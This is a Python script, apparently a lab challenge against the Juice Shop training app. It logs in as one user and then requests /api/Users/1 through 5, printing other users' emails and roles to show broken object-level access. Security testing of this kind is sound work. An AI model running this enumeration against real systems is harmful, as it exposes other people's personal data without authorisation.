#!/usr/bin/env python3
"""
juice_challenge_03_bola_user_id.py — Broken Object Level Access on /api/Users.

A legitimate user logs in and reads their OWN record (baseline). Then, with the
same valid session, we enumerate /api/Users/1, /api/Users/2, ... . If the API
returns 200 with another user's data (email, role), that's a BOLA.
Run: python3 juice_challenge_03_bola_user_id.py [--config path/to/juice_config.yaml]
"""
import argparse
import os
import sys

import requests

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import juice_common as jc


def find_config():
    if os.path.exists("juice_config.yaml"):
        return "juice_config.yaml"
    return os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "juice_config.yaml")


def main():
    ap = argparse.ArgumentParser(description="BOLA on /api/Users/{id}")
    ap.add_argument("--config", default=find_config())
    args = ap.parse_args()

    cfg = jc.load_config(args.config)
    base = jc.base_url(cfg)
    tout = jc.timeout(cfg)
    u = jc.known_users(cfg)[0]

    token = jc.login(base, u["email"], u["password"], jc.consumer_headers(803), tout)
    if not token:
        print("login failed, skipping")
        return
    hdrs = jc.auth_headers(token)

    own_id = jc.get_user_id(base, token, tout)
    print(f"authenticated as {u['email']} (own user id = {own_id})")

    if own_id:
        r = requests.get(f"{base}/api/Users/{own_id}", headers=hdrs, timeout=tout)
        print(f"baseline  GET /api/Users/{own_id} (own)     -> HTTP {r.status_code}")

    exposed = 0
    for i in range(1, 6):
        if i == own_id:
            continue
        r = requests.get(f"{base}/api/Users/{i}", headers=hdrs, timeout=tout)
        foreign = r.status_code == 200
        if foreign:
            exposed += 1
            try:
                body = r.json()
                print(f"bola      GET /api/Users/{i} (foreign) -> HTTP {r.status_code} [EXPOSED] email={body.get('email')} role={body.get('role')}")
            except ValueError:
                print(f"bola      GET /api/Users/{i} (foreign) -> HTTP {r.status_code} [EXPOSED] (non-JSON)")
        else:
            print(f"bola      GET /api/Users/{i} (foreign) -> HTTP {r.status_code}")

    print(f"\nDone — {exposed} foreign user record(s) exposed to a non-owner token.")


if __name__ == "__main__":
    main()
